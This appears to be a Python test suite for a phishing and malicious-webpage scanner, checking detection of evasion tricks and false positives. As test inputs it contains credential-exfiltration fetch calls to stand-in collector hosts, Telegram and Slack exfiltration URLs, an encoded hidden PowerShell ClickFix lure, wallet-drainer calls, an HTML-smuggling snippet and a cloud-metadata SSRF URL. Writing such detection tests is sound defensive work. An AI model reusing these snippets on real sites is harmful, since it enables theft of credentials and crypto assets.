from __future__ import annotations

import asyncio
import os
import sqlite3
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from tests.helpers import run_static_pipeline as _run_static_pipeline

from backend.analyzers.dom_analyzer import analyze_dom
from backend.analyzers.js_analyzer import analyze_js
from backend.analyzers.scorer import compute_contextual_risk
from backend.analyzers.url_analyzer import (
    analyze_url,
    get_public_suffix,
    get_registrable_domain,
    is_trusted_hostname,
)
from backend.analyzers.web3_analyzer import analyze_web3
from backend.fetcher import FetchResult, SSRFBlockedError, validate_and_resolve_url
from backend.main import (
    API_TOKEN,
    execute_scan,
    is_allowed_host,
    is_allowed_origin,
    storage,
    verify_api_request_security,
)
from backend.models import DomStats, NetworkInfo, ScanReport, ScanRequest
from backend.storage import ScanStorage, build_cache_key
from backend.unpacker import unpack_content


class TestAnalyzersAndDetection(unittest.TestCase):
    # =========================================================================
    # 1. Все 11 исходных приёмов обхода (включая расширенный тест atob)
    # =========================================================================
    def test_all_11_original_evasion_scenarios(self) -> None:
        neutral_url = "https://neutral-portal-check.com/page"

        # 1) Токен Telegram разбит на части ("api.tele"+"gram.org")
        s1_score, s1_verdict, _, s1_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>Welcome</p></body></html>",
            ['const u = "https://api.tele" + "gram.org/bot123456789:AAH_SecretToken123456789/sendMessage";'],
        )
        self.assertIn("DOM_EXFIL_TELEGRAM_BOT", s1_ids)
        self.assertGreaterEqual(s1_score, 65)
        self.assertIn(s1_verdict, {"DANGEROUS", "CRITICAL"})

        # 2) window["ethereum"], "eth_"+"sign" (дрейнер)
        s2_score, s2_verdict, _, s2_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>Claim</p></body></html>",
            ['window["ethereum"].request({ method: "eth_" + "sign" });'],
        )
        self.assertIn("WEB3_PERMIT_BLIND_SIGN", s2_ids)
        self.assertIn("COMPOUND_WEB3_DRAINER", s2_ids)
        self.assertEqual(s2_verdict, "CRITICAL")
        self.assertGreaterEqual(s2_score, 80)

        # 3) atob через window["at"+"ob"] — проверяем все 4 вариации (включая короткий base64 и алиас)
        for atob_script in (
            'document.write(window["at" + "ob"]("PGlucHV0IHR5cGU9cGFzc3dvcmQ+"));',
            'eval(window["at" + "ob"]("YWxlcnQoMSk="));',
            'const b = "PGlucHV0IHR5cGU9cGFzc3dvcmQ+"; document.write(window["at"+"ob"](b));',
            'const fn = window["at"+"ob"]; document.write(fn("PGlucHV0IHR5cGU9cGFzc3dvcmQ+"));',
        ):
            with self.subTest(atob_script=atob_script):
                s3_score, s3_verdict, _, s3_ids = _run_static_pipeline(
                    neutral_url,
                    "<html><body><p>Loading</p></body></html>",
                    [atob_script],
                )
                self.assertIn("UNPACK_HIDDEN_PAYLOAD", s3_ids)
                self.assertIn(s3_verdict, {"DANGEROUS", "CRITICAL"})
                self.assertGreaterEqual(s3_score, 65)

        # 4) Скрытый iframe через CSS-класс в <style>, а не inline style
        s4_score, s4_verdict, _, s4_ids = _run_static_pipeline(
            neutral_url,
            """
            <html>
              <head><style>.ghost-frame { display: none; }</style></head>
              <body>
                <p>Normal content text.</p>
                <iframe class="ghost-frame" src="https://external-loader.org/frame"></iframe>
              </body>
            </html>
            """,
        )
        self.assertIn("DOM_HIDDEN_IFRAME", s4_ids)
        self.assertGreaterEqual(s4_score, 35)
        self.assertEqual(s4_verdict, "SUSPICIOUS")

        # 5) Команда PowerShell в видимом тексте страницы с приманкой Win+R / Ctrl+V
        s5_score, s5_verdict, _, s5_ids = _run_static_pipeline(
            neutral_url,
            """
            <html><body>
              <h2>Verify you are human</h2>
              <p>Press Win + R, then press Ctrl + V and hit Enter:</p>
              <code>powershell.exe -w hidden -EncodedCommand SUVYIChOZXctT2JqZWN0KQ==</code>
            </body></html>
            """,
        )
        self.assertIn("DOM_CLICKFIX_TEXT_LURE", s5_ids)
        self.assertEqual(s5_verdict, "CRITICAL")
        self.assertGreaterEqual(s5_score, 80)

        # 6) Страница из одной картинки с QR-кодом (Quishing)
        s6_score, s6_verdict, _, s6_ids = _run_static_pipeline(
            neutral_url,
            '<html><body><img src="/assets/login-qr-code.png" alt="Scan QR"></body></html>',
        )
        self.assertIn("DOM_QUISHING_OR_IMAGE_LURE", s6_ids)
        self.assertEqual(s6_verdict, "SUSPICIOUS")

        # 7) <meta http-equiv="refresh"> на фишинговый сайт
        s7_score, s7_verdict, _, s7_ids = _run_static_pipeline(
            neutral_url,
            """
            <html>
              <head><meta http-equiv="refresh" content="0; url=https://paypa1-login.top/verify"></head>
              <body><p>Redirecting...</p></body>
            </html>
            """,
        )
        self.assertIn("DOM_META_REFRESH_REDIRECT", s7_ids)
        self.assertIn("URL_BRAND_TYPOSQUATTING", s7_ids)
        self.assertEqual(s7_verdict, "CRITICAL")

        # 8) 12 полей <input> под seed-фразу БЕЗ слов «seed» и «mnemonic»
        inputs_12 = "".join(f'<input type="text" name="w{i}">' for i in range(1, 13))
        s8_score, s8_verdict, _, s8_ids = _run_static_pipeline(
            neutral_url,
            f"<html><body><p>Enter your 12 words below:</p><form>{inputs_12}</form></body></html>",
        )
        self.assertIn("DOM_SEED_PHRASE_HARVEST", s8_ids)
        self.assertIn(s8_verdict, {"DANGEROUS", "CRITICAL"})

        # 9) Форма пароля, данные уходят через fetch на чужой хост
        s9_score, s9_verdict, _, s9_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>Sign in to portal</p><form><input type='password' id='p'></form></body></html>",
            ['fetch("https://foreign-collector.org/steal", { method: "POST", body: document.getElementById("p").value });'],
        )
        self.assertIn("DOM_JS_CREDENTIAL_EXFIL", s9_ids)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", s9_ids)
        self.assertEqual(s9_verdict, "CRITICAL")
        self.assertGreaterEqual(s9_score, 85)

        # 10) Бренд «Sign in to your Google account» в <h1>, а не в <title>, плюс пароль
        s10_score, s10_verdict, _, s10_ids = _run_static_pipeline(
            neutral_url,
            """
            <html>
              <head><title>Auth Portal</title></head>
              <body>
                <h1>Sign in to your Google account</h1>
                <form><input type="password" name="pwd"></form>
              </body>
            </html>
            """,
        )
        self.assertIn("DOM_TITLE_BRAND_MISMATCH", s10_ids)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", s10_ids)
        self.assertEqual(s10_verdict, "CRITICAL")
        self.assertGreaterEqual(s10_score, 90)

        # 11) Поле пароля создаётся скриптом ("pass"+"word")
        s11_score, s11_verdict, _, s11_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>Welcome to portal login</p><input id='f'></body></html>",
            ['const el = document.getElementById("f"); el.type = "pass" + "word";'],
        )
        self.assertIn("JS_DYNAMIC_PASSWORD_INPUT", s11_ids)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", s11_ids)
        self.assertEqual(s11_verdict, "CRITICAL")
        self.assertGreaterEqual(s11_score, 90)

    # =========================================================================
    # 2. Все 6 НОВЫХ приёмов обхода (join("."), шаблонные строки, .reverse(), !0, гомоглифы, -webkit-text-security)
    # =========================================================================
    def test_all_6_new_evasion_techniques(self) -> None:
        neutral_url = "https://neutral-portal-check.com/page"

        # Новый обход 1: ["api","telegram","org"].join(".")
        n1_score, n1_verdict, _, n1_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>App</p></body></html>",
            ['const host = ["api", "telegram", "org"].join("."); fetch("https://" + host + "/bot123456789:AAH_SecretToken123456789/sendMessage");'],
        )
        self.assertIn("DOM_EXFIL_TELEGRAM_BOT", n1_ids)
        self.assertGreaterEqual(n1_score, 65)
        self.assertIn(n1_verdict, {"DANGEROUS", "CRITICAL"})

        # Новый обход 2: Шаблонная строка `https://api.${d}.org/...`
        n2_score, n2_verdict, _, n2_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>App</p></body></html>",
            ['const d = "telegram"; fetch(`https://api.${d}.org/bot123456789:AAH_SecretToken123456789/sendMessage`);'],
        )
        self.assertIn("DOM_EXFIL_TELEGRAM_BOT", n2_ids)
        self.assertGreaterEqual(n2_score, 65)
        self.assertIn(n2_verdict, {"DANGEROUS", "CRITICAL"})

        # Новый обход 3: Строка записана задом наперёд и развёрнута .reverse()
        reversed_tg = "https://api.telegram.org/bot123456789:AAH_SecretToken123456789/sendMessage"[::-1]
        n3_score, n3_verdict, _, n3_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>App</p></body></html>",
            [f'const u = "{reversed_tg}".split("").reverse().join(""); fetch(u);'],
        )
        self.assertIn("DOM_EXFIL_TELEGRAM_BOT", n3_ids)
        self.assertGreaterEqual(n3_score, 65)
        self.assertIn(n3_verdict, {"DANGEROUS", "CRITICAL"})

        # Новый обход 4: Дрейнер через contract.setApprovalForAll(spender, !0) (!0 вместо true)
        n4_score, n4_verdict, _, n4_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>NFT Mint</p></body></html>",
            ["contract.setApprovalForAll(spender, !0);"],
        )
        self.assertIn("WEB3_DRAINER_APPROVAL", n4_ids)
        self.assertGreaterEqual(n4_score, 65)
        self.assertIn(n4_verdict, {"DANGEROUS", "CRITICAL"})

        # Новый обход 5: Бренд с гомоглифами (кириллические «і», «о») в <h1>
        # 'Gооgle' с кириллическими 'о' (\u043e) и 'Mіcrosoft' с кириллической 'і' (\u0456)
        n5_score, n5_verdict, _, n5_ids = _run_static_pipeline(
            neutral_url,
            """
            <html><body>
              <h1>Sign in to G\u043e\u043egle</h1>
              <form><input type="password" name="p"></form>
            </body></html>
            """,
        )
        self.assertIn("DOM_HOMOGLYPH_BRAND_SPOOF", n5_ids)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", n5_ids)
        self.assertEqual(n5_verdict, "CRITICAL")
        self.assertGreaterEqual(n5_score, 90)

        # Новый обход 6: Бренд в заголовке и поле пароля, замаскированное как type="text" с -webkit-text-security
        n6_score, n6_verdict, _, n6_ids = _run_static_pipeline(
            neutral_url,
            """
            <html><body>
              <h1>Sign in to PayPal</h1>
              <form>
                <input type="text" name="user">
                <input type="text" name="pass" style="-webkit-text-security: disc;">
              </form>
            </body></html>
            """,
        )
        self.assertIn("DOM_DISGUISED_PASSWORD_INPUT", n6_ids)
        self.assertIn("DOM_TITLE_BRAND_MISMATCH", n6_ids)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", n6_ids)
        self.assertEqual(n6_verdict, "CRITICAL")
        self.assertEqual(n6_score, 100)

    # =========================================================================
    # 6. Тесты хостингов пользовательского контента и PSL
    # =========================================================================
    def test_user_content_hosts_and_public_suffix_list(self) -> None:
        for host in (
            "evil.github.io",
            "github.io",
            "raw.githubusercontent.com",
            "storage.googleapis.com",
            "docs.google.com",
            "sites.google.com",
            "evil.google.com",
        ):
            self.assertFalse(is_trusted_hostname(host))

        self.assertEqual(get_public_suffix("evil.co.uk"), "co.uk")
        self.assertEqual(get_registrable_domain("evil.co.uk"), "evil.co.uk")
        self.assertEqual(get_registrable_domain("phish-paypal.com.br"), "phish-paypal.com.br")
        self.assertEqual(get_registrable_domain("attacker.github.io"), "attacker.github.io")

    # =========================================================================
    # 19. Тест почтовых ссылок mailto: (нет ложного Userinfo Spoofing, но ловит фишинговый домен)
    # =========================================================================
    def test_mailto_links_no_false_userinfo_spoofing(self) -> None:
        # Обычная ссылка mailto: из Gmail не должна превращаться в https://mailto:... и давать DANGEROUS
        rep_clean = asyncio.run(
            execute_scan(
                ScanRequest(
                    url="mailto:allyson.whelan@immersivelabs.com",
                    force_rescan=True,
                )
            )
        )
        self.assertEqual(rep_clean.target_url, "mailto:allyson.whelan@immersivelabs.com")
        self.assertEqual(rep_clean.verdict, "SAFE")
        self.assertEqual(rep_clean.risk_score, 0)
        self.assertNotIn("URL_USERINFO_SPOOF", {f.id for f in rep_clean.findings})

        # Фишинговый домен в mailto: по-прежнему детектируется по тайпосквоттингу и опасному TLD
        rep_phish_mail = asyncio.run(
            execute_scan(
                ScanRequest(
                    url="mailto:security@paypa1-verify.top",
                    force_rescan=True,
                )
            )
        )
        phish_ids = {f.id for f in rep_phish_mail.findings}
        self.assertIn("URL_BRAND_TYPOSQUATTING", phish_ids)
        self.assertIn("URL_HIGH_RISK_TLD", phish_ids)
        self.assertNotIn("URL_USERINFO_SPOOF", phish_ids)
        self.assertIn(rep_phish_mail.verdict, {"DANGEROUS", "CRITICAL"})

        # Google Docs с внутренним JS-конфигом accounts.google.com/logout не должен давать ложный BitB CRITICAL
        gdoc_score, gdoc_verdict, _, gdoc_ids = _run_static_pipeline(
            "https://docs.google.com/document/d/1ctd1S1IkKzcI_Eq-3L0aPjuskSqvgEYBLJaETU7aCnU/edit?usp=sharing",
            (
                "<html><head><title>Project Notes - Google Docs</title></head>"
                "<body><p>Shared document</p>"
                '<script>var cfg = {"logout":"https://accounts.google.com/logout?continue\\u003dhttps://docs.google.com/"};</script>'
                "</body></html>"
            ),
        )
        self.assertNotIn("DOM_BITB_FAKE_WINDOW", gdoc_ids)
        self.assertLess(gdoc_score, 50)
        self.assertNotIn(gdoc_verdict, {"DANGEROUS", "CRITICAL"})

        # Официальный редирект Google c.gle -> accounts.google.com?continue=http://search.google.com/...
        # (same-site continue + <noscript><meta refresh> на доверенном accounts.google.com) -> SAFE!
        google_signin_fetch = FetchResult(
            final_url=(
                "https://accounts.google.com/v3/signin/identifier"
                "?continue=http://search.google.com/local/writereview?placeid%3DChIJ123&flowName=GlifWebSignIn"
            ),
            status_code=200,
            content_type="text/html; charset=utf-8",
            redirect_chain=[
                "https://c.gle/AGSJxQxDemo",
                "http://search.google.com/local/writereview?placeid=ChIJ123",
                "https://accounts.google.com/ServiceLogin?continue=http://search.google.com/local/writereview",
                "https://accounts.google.com/v3/signin/identifier?continue=http://search.google.com/local/writereview?placeid%3DChIJ123",
            ],
            ip_address="142.251.127.84",
            ssl_valid=True,
            html_text=(
                '<html><head><noscript><meta http-equiv="refresh" content="0; url=/v3/signin/rejected?continue=http://search.google.com/local/writereview"></noscript></head>'
                '<body><form><input type="password" name="Passwd"></form>'
                '<script>var x = "\\x69\\x6e\\x74\\x65\\x67\\x43\\x68\\x65\\x63\\x6b";</script>'
                "</body></html>"
            ),
            inline_scripts=['var x = "\\x69\\x6e\\x74\\x65\\x67\\x43\\x68\\x65\\x63\\x6b";'],
        )
        with patch("backend.main.safe_fetch_page", return_value=google_signin_fetch):
            rep_gsignin = asyncio.run(
                execute_scan(ScanRequest(url="https://c.gle/AGSJxQxDemo", force_rescan=True))
            )
            self.assertEqual(rep_gsignin.verdict, "SAFE")
            self.assertTrue(rep_gsignin.network.is_trusted_domain)
            self.assertNotIn("URL_OPEN_REDIRECT", {f.id for f in rep_gsignin.findings})
            self.assertNotIn("DOM_META_REFRESH_REDIRECT", {f.id for f in rep_gsignin.findings})

        # Но настоящий внешний Open Redirect и UGC-редирект на accounts.google.com по-прежнему ловятся!
        redir_ext = analyze_url(
            "https://accounts.google.com/v3/signin/identifier?continue=https://evil-phish.xyz/login",
            "https://accounts.google.com/v3/signin/identifier?continue=https://evil-phish.xyz/login",
            ["https://accounts.google.com/v3/signin/identifier?continue=https://evil-phish.xyz/login"],
        )
        self.assertIn("URL_OPEN_REDIRECT", {f.id for f in redir_ext.findings})
        self.assertFalse(redir_ext.is_trusted_domain)

        redir_ugc = analyze_url(
            "https://accounts.google.com/v3/signin/identifier?continue=https://sites.google.com/view/phish",
            "https://accounts.google.com/v3/signin/identifier?continue=https://sites.google.com/view/phish",
            ["https://accounts.google.com/v3/signin/identifier?continue=https://sites.google.com/view/phish"],
        )
        self.assertIn("URL_OPEN_REDIRECT", {f.id for f in redir_ugc.findings})
        self.assertFalse(redir_ugc.is_trusted_domain)

        # Официальные страницы в Facebook / Instagram с ServerJS data-URI, "qr_code" в <script> и video requestFullScreen -> SAFE
        for social_url in (
            "https://www.facebook.com/GoogleMaps/",
            "https://www.instagram.com/googlemaps/",
        ):
            sc_score, sc_verdict, _, sc_ids = _run_static_pipeline(
                social_url,
                (
                    "<html><body><h1>Google Maps</h1>"
                    '<script src="data:application/javascript;base64,cmVxdWlyZUxhenkoWyJTZXJ2ZXJKU1BheWxvYWRMaXN0ZW5lciJdKTs="></script>'
                    '<script>var cfg = {"feature":"qr_code"}; video.requestFullScreen();</script>'
                    "</body></html>"
                ),
                ['var cfg = {"feature":"qr_code"}; video.requestFullScreen();'],
            )
            self.assertEqual(sc_verdict, "SAFE", f"Ложное срабатывание на {social_url}: {sc_score}, {sc_ids}")
            self.assertEqual(sc_score, 0)

    def test_isolated_js_normalization_strict_eval_and_benign_hidden_iframes(self) -> None:
        from backend.analyzers.js_analyzer import analyze_js
        from backend.unpacker import normalize_and_fold_js, unpack_content

        # 1) Изоляция нормализации между скриптами: алиас var r = decodeURIComponent из 1-го скрипта
        #    НЕ должен протекать во 2-й скрипт (как происходило между gtag.js и criteo/ld.js)
        script_a = "var r = decodeURIComponent; console.log(r('hello'));"
        script_b = 'this.queueAndEval(r([{event:"flush"},{event:"setRequestType",type:"beacon"}]));'
        unpack_res = unpack_content("https://example-etf.com/page", "<html></html>", [script_a, script_b])
        js_res = analyze_js(
            html_text="<html></html>",
            scripts_list=[script_a, script_b],
            unpacked_fragments=unpack_res.unpacked_fragments,
            is_trusted_domain=False,
            normalized_scripts=unpack_res.normalized_scripts,
            norm_techniques=unpack_res.techniques_detected,
        )
        self.assertNotIn("JS_DYNAMIC_EXEC_DECODE", {f.id for f in js_res.findings})

        # 2) _DYNAMIC_EXEC_RE: регистрозависимость и границы идентификаторов
        benign_calls = [
            "this.queueAndEval(decodeURIComponent(x));",
            "obj.eval(atob(x));",
            "myEval(unescape(x));",
            "customFunction(String.fromCharCode(65));",
        ]
        for code in benign_calls:
            with self.subTest(benign_js=code):
                r = analyze_js("", [code], [], False)
                self.assertNotIn("JS_DYNAMIC_EXEC_DECODE", {f.id for f in r.findings})

        malicious_calls = [
            'eval(atob("YWxlcnQoMSk="));',
            "window.eval(decodeURIComponent(payload));",
            "new Function(String.fromCharCode(97, 108, 101, 114, 116));",
            'document.write(unescape("%3Cscript%3E"));',
            'const dec = window.atob; eval(dec("YWxlcnQoMSk="));',
        ]
        for code in malicious_calls:
            with self.subTest(malicious_js=code):
                r = analyze_js("", [code], [], False)
                self.assertIn("JS_DYNAMIC_EXEC_DECODE", {f.id for f in r.findings})

        # 3) _FUNC_CALL_IDENT_RE не переписывает методы объектов (obj.dec(...)) и объявления функций
        norm_method, _ = normalize_and_fold_js("const dec = window.atob; obj.dec('abc'); function dec(x){return x;}")
        self.assertIn("obj.dec('abc')", norm_method)
        self.assertIn("function dec(x)", norm_method)

        # 4) Скрытые <iframe>: GTM <noscript> и same-site не дают ложных срабатываний,
        #    а внешний недоверенный скрытый <iframe> по-прежнему ловится
        benign_iframe_html = """
        <html><body>
          <noscript>
            <iframe src="https://www.googletagmanager.com/ns.html?id=GTM-PH2RKKS8"
                    height="0" width="0" style="display:none;visibility:hidden"></iframe>
          </noscript>
          <iframe src="/silent-refresh.html" style="display:none"></iframe>
          <iframe src="https://challenges.cloudflare.com/turnstile" width="0" height="0"></iframe>
        </body></html>
        """
        dom_benign = analyze_dom("https://example-etf.com/page", benign_iframe_html, [], [], False)
        self.assertNotIn("DOM_HIDDEN_IFRAME", {f.id for f in dom_benign.findings})

        evil_iframe_html = """
        <html><body>
          <iframe src="https://evil-exploit-gate.xyz/load" height="0" width="0" style="display:none"></iframe>
        </body></html>
        """
        dom_evil = analyze_dom("https://example-etf.com/page", evil_iframe_html, [], [], False)
        self.assertIn("DOM_HIDDEN_IFRAME", {f.id for f in dom_evil.findings})

    # =========================================================================
    # 28. Этап 2: высокоточные контекстные проверки (AiTM, 1-й шаг входа, новые exfil, HTML Smuggling, DDNS/redirect)
    # =========================================================================
    def test_stage2_high_precision_contextual_detectors(self) -> None:
        # 1) AiTM / Evilginx: чужой домен с <link rel="canonical"> или login-CDN Microsoft + 1-й шаг входа (email-only)
        aitm_html = """
        <html><head>
          <title>Sign in to your account</title>
          <link rel="canonical" href="https://login.microsoftonline.com/common/oauth2/authorize">
        </head><body>
          <h1>Sign in</h1>
          <form method="POST">
            <input type="email" name="loginfmt" autocomplete="username" placeholder="Email, phone, or Skype">
            <button type="submit">Next</button>
          </form>
        </body></html>
        """
        s_aitm, v_aitm, _, f_aitm = _run_static_pipeline("https://sso-corp-portal.example/auth", aitm_html, [])
        self.assertIn("DOM_AITM_BRAND_CANONICAL_MISMATCH", f_aitm)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", f_aitm)
        self.assertEqual(v_aitm, "CRITICAL", f"AiTM должен быть CRITICAL, получено {v_aitm} ({s_aitm}): {f_aitm}")

        # 1b) 1-й шаг входа с брендом в заголовке (Google) на чужом домене без type="password" -> CRITICAL
        first_step_brand_html = """
        <html><head><title>Google — Sign in</title></head><body>
          <h1>Sign in</h1>
          <form><input type="email" autocomplete="username" placeholder="Email or phone"><button>Next</button></form>
        </body></html>
        """
        s_fs, v_fs, _, f_fs = _run_static_pipeline("https://accounts-portal-check.example/", first_step_brand_html, [])
        self.assertIn("DOM_TITLE_BRAND_MISMATCH", f_fs)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", f_fs)
        self.assertEqual(v_fs, "CRITICAL")

        # 1c) Обычная подписка на рассылку (newsletter) с email-полем и упоминанием Google в статье -> SAFE (0% FP)
        newsletter_html = """
        <html><head><title>Weekly Tech Digest — Google News Roundup</title></head><body>
          <h1>Subscribe to our newsletter</h1>
          <form><input type="email" placeholder="Your email"><button>Subscribe</button></form>
        </body></html>
        """
        s_nl, v_nl, _, f_nl = _run_static_pipeline("https://tech-digest-blog.example/", newsletter_html, [])
        self.assertEqual(v_nl, "SAFE", f"Подписка на рассылку дала {v_nl} ({s_nl}): {f_nl}")
        self.assertNotIn("COMPOUND_CREDENTIAL_PHISHING", f_nl)

        # 2) Расширенные каналы эксфильтрации: Slack Webhook всегда CRITICAL,
        #    а Google Forms / Webhook.site / EmailJS / Web3Forms срабатывают ТОЛЬКО с полем пароля/seed
        slack_url = "https://hooks.slack.com/" + "services/T01234567/B01234567/" + "abcdefghijklmnopqrstuvwx"
        slack_js = f'fetch("{slack_url}", {{method:"POST"}});'
        _, v_slack, _, f_slack = _run_static_pipeline("https://neutral-site.example/", "<html><body>Hello</body></html>", [slack_js])
        self.assertIn("DOM_EXFIL_SLACK_WEBHOOK", f_slack)
        self.assertIn(v_slack, {"DANGEROUS", "CRITICAL"})

        # Контактная форма на лендинге через EmailJS / Web3Forms БЕЗ поля пароля -> SAFE (0% FP)
        contact_html = '<html><body><form action="https://api.web3forms.com/submit" method="POST"><input name="name"><input type="email"><textarea name="message"></textarea></form></body></html>'
        s_contact, v_contact, _, f_contact = _run_static_pipeline("https://agency-landing.example/contact", contact_html, [])
        self.assertEqual(v_contact, "SAFE", f"Контактная форма Web3Forms дала {v_contact} ({s_contact}): {f_contact}")
        self.assertNotIn("DOM_EXFIL_THIRD_PARTY_WEBHOOK", f_contact)

        # Та же отправка на Google Forms / Webhook.site, но С полем пароля -> CRITICAL
        gforms_phish_html = """
        <html><body>
          <form action="https://docs.google.com/forms/d/e/1FAIpQLSfFakeId123/formResponse" method="POST">
            <input type="email" name="entry.1"><input type="password" name="entry.2">
          </form>
        </body></html>
        """
        _, v_gf, _, f_gf = _run_static_pipeline("https://verify-account-now.example/", gforms_phish_html, [])
        self.assertIn("DOM_EXFIL_THIRD_PARTY_WEBHOOK", f_gf)
        self.assertEqual(v_gf, "CRITICAL")

        # 3) HTML Smuggling: atob + Uint8Array + Blob(application/octet-stream) + createObjectURL + .click() -> DANGEROUS,
        #    а легитимный экспорт CSV -> SAFE (0% FP)
        smuggling_js = """
        const raw = atob("UEsDBAoAAAAAA...");
        const bytes = new Uint8Array(raw.length);
        for (let i = 0; i < raw.length; i++) bytes[i] = raw.charCodeAt(i);
        const blob = new Blob([bytes], { type: "application/octet-stream" });
        const a = document.createElement("a");
        a.href = URL.createObjectURL(blob);
        a.download = "Invoice_2026.iso";
        a.click();
        """
        _, v_smug, _, f_smug = _run_static_pipeline("https://docs-delivery.example/invoice", "<html><body>Downloading...</body></html>", [smuggling_js])
        self.assertIn("JS_HTML_SMUGGLING", f_smug)
        self.assertIn(v_smug, {"DANGEROUS", "CRITICAL"})

        csv_export_js = """
        const csv = "col1,col2\\n1,2";
        const blob = new Blob([csv], { type: "text/csv" });
        const a = document.createElement("a");
        a.href = URL.createObjectURL(blob);
        a.download = "report.csv";
        a.click();
        """
        s_csv, v_csv, _, f_csv = _run_static_pipeline("https://analytics-tool.example/export", "<html><body>Export</body></html>", [csv_export_js])
        self.assertNotIn("JS_HTML_SMUGGLING", f_csv)
        self.assertEqual(v_csv, "SAFE", f"Экспорт CSV дал {v_csv} ({s_csv}): {f_csv}")

        # 4) Инфраструктурные модификаторы: DDNS / облачный бакет в одиночку -> SAFE (12 баллов),
        #    но с формой пароля -> DANGEROUS/CRITICAL; кросс-доменный редирект на молодой домен с формой -> CRITICAL
        s_r2_doc, v_r2_doc, _, f_r2_doc = _run_static_pipeline(
            "https://pub-12345.r2.dev/brochure.html", "<html><body><h1>Product Brochure</h1></body></html>", []
        )
        self.assertIn("URL_DDNS_OR_CLOUD_BUCKET", f_r2_doc)
        self.assertEqual(v_r2_doc, "SAFE")
        self.assertLess(s_r2_doc, 20)

        _, v_r2_pwd, _, f_r2_pwd = _run_static_pipeline(
            "https://pub-12345.r2.dev/login.html",
            "<html><body><form><input type='email'><input type='password'></form></body></html>",
            [],
        )
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", f_r2_pwd)
        self.assertIn(v_r2_pwd, {"DANGEROUS", "CRITICAL"})

        # Кросс-доменный редирект с сокращателя/прокладки на молодой домен (5 дней) с формой входа
        url_redir = analyze_url(
            "https://short-link-gate.example/go",
            "https://fresh-login-portal.example/signin",
            ["https://short-link-gate.example/go", "https://fresh-login-portal.example/signin"],
        )
        self.assertTrue(url_redir.has_cross_domain_redirect)
        dom_redir = analyze_dom(
            "https://fresh-login-portal.example/signin",
            "<html><body><h1>Sign in</h1><form><input type='email'><input type='password'></form></body></html>",
            [],
            [],
            False,
        )
        js_empty = analyze_js("", [], [], False)
        web3_empty = analyze_web3("", [], [], False)
        unpack_empty = unpack_content("https://fresh-login-portal.example/signin", "", [])
        score_rd, verdict_rd, _, findings_rd = compute_contextual_risk(
            url_res=url_redir,
            dom_res=dom_redir,
            js_res=js_empty,
            web3_res=web3_empty,
            unpack_res=unpack_empty,
            ssl_valid=True,
            domain_age_days=5,
        )
        rd_ids = {f.id for f in findings_rd}
        self.assertIn("COMPOUND_REDIRECT_TO_YOUNG_LOGIN", rd_ids)
        self.assertIn(verdict_rd, {"DANGEROUS", "CRITICAL"})
        self.assertGreaterEqual(score_rd, 70)

    # =========================================================================
    # 29. Этап 3: многоуровневая реакция recommended_action (hard_block / soft_warn / runtime_guard / allow)
    # =========================================================================
    def test_stage3_recommended_action_tiers_and_backcompat(self) -> None:
        from backend.analyzers.scorer import compute_recommended_action
        from backend.models import Finding

        # 1) SAFE / UNKNOWN -> allow
        self.assertEqual(compute_recommended_action("SAFE", 10, []), "allow")
        self.assertEqual(compute_recommended_action("UNKNOWN", 0, []), "allow")

        # 2) SUSPICIOUS -> runtime_guard (без блокировки загрузки сайта)
        self.assertEqual(compute_recommended_action("SUSPICIOUS", 32, []), "runtime_guard")

        # 3) DANGEROUS (50-79) только по эвристикам -> soft_warn
        heuristic_findings = [
            Finding(id="URL_HIGH_RISK_TLD", category="url_spoofing", severity="medium", score_impact=18, title="TLD", description=""),
            Finding(id="JS_OBFUSCATION_PACKER", category="exploit_js", severity="high", score_impact=32, title="Obf", description=""),
        ]
        self.assertEqual(compute_recommended_action("DANGEROUS", 50, heuristic_findings), "soft_warn")

        # 4) DANGEROUS с высокоуверенным индикатором (например, JS_HTML_SMUGGLING или DOM_EXFIL_SLACK_WEBHOOK) -> hard_block
        high_conf_finding = [
            Finding(id="JS_HTML_SMUGGLING", category="exploit_js", severity="high", score_impact=55, title="Smuggling", description=""),
        ]
        self.assertEqual(compute_recommended_action("DANGEROUS", 55, high_conf_finding), "hard_block")

        # 5) CRITICAL -> hard_block всегда
        self.assertEqual(compute_recommended_action("CRITICAL", 85, heuristic_findings), "hard_block")

        # 6) Обратная совместимость ScanReport.from_dict (старые записи SQLite без поля recommended_action)
        legacy_dict = {
            "scan_id": "legacy-1",
            "target_url": "https://example.org",
            "final_url": "https://example.org",
            "timestamp": "2026-01-01T00:00:00Z",
            "risk_score": 30,
            "verdict": "SUSPICIOUS",
            "summary": "Suspicious",
            "network": {},
            "findings": [],
            "dom_stats": {},
        }
        restored = ScanReport.from_dict(legacy_dict)
        self.assertEqual(restored.recommended_action, "runtime_guard")
        self.assertEqual(restored.checks, [])

    # =========================================================================
    # 16. Тесты 2-го этапа Playwright: runtime-ловушки и полный повторный анализ при авто-эскалации
    # =========================================================================
    def test_playwright_stage2_runtime_hooks_and_full_reanalysis(self) -> None:
        from backend.headless import HeadlessInspectResult, evaluate_headless_telemetry

        # 1) Проверка чистой функции оценки runtime-телеметрии (Web3 honeypot, Clipboard, Exfil, SSRF, Foreign POST)
        hl_tel = HeadlessInspectResult(
            executed=True,
            intercepted_clipboard_writes=["powershell.exe -w hidden -EncodedCommand SUVYIA=="],
            intercepted_web3_calls=[{"method": "eth_sign", "params": '["0xdead","0x1234","setApprovalForAll"]'}],
            runtime_exfil_urls=["https://api.telegram.org/bot99887766:AAH_SecretToken123456/sendMessage"],
            blocked_ssrf_subrequests=["http://169.254.169.254/latest/meta-data/"],
            disguised_password_inputs=1,
            external_post_requests=["https://evil-collector.org/steal"],
        )
        evaluate_headless_telemetry(hl_tel, "https://airdrop-claim-check.org/")
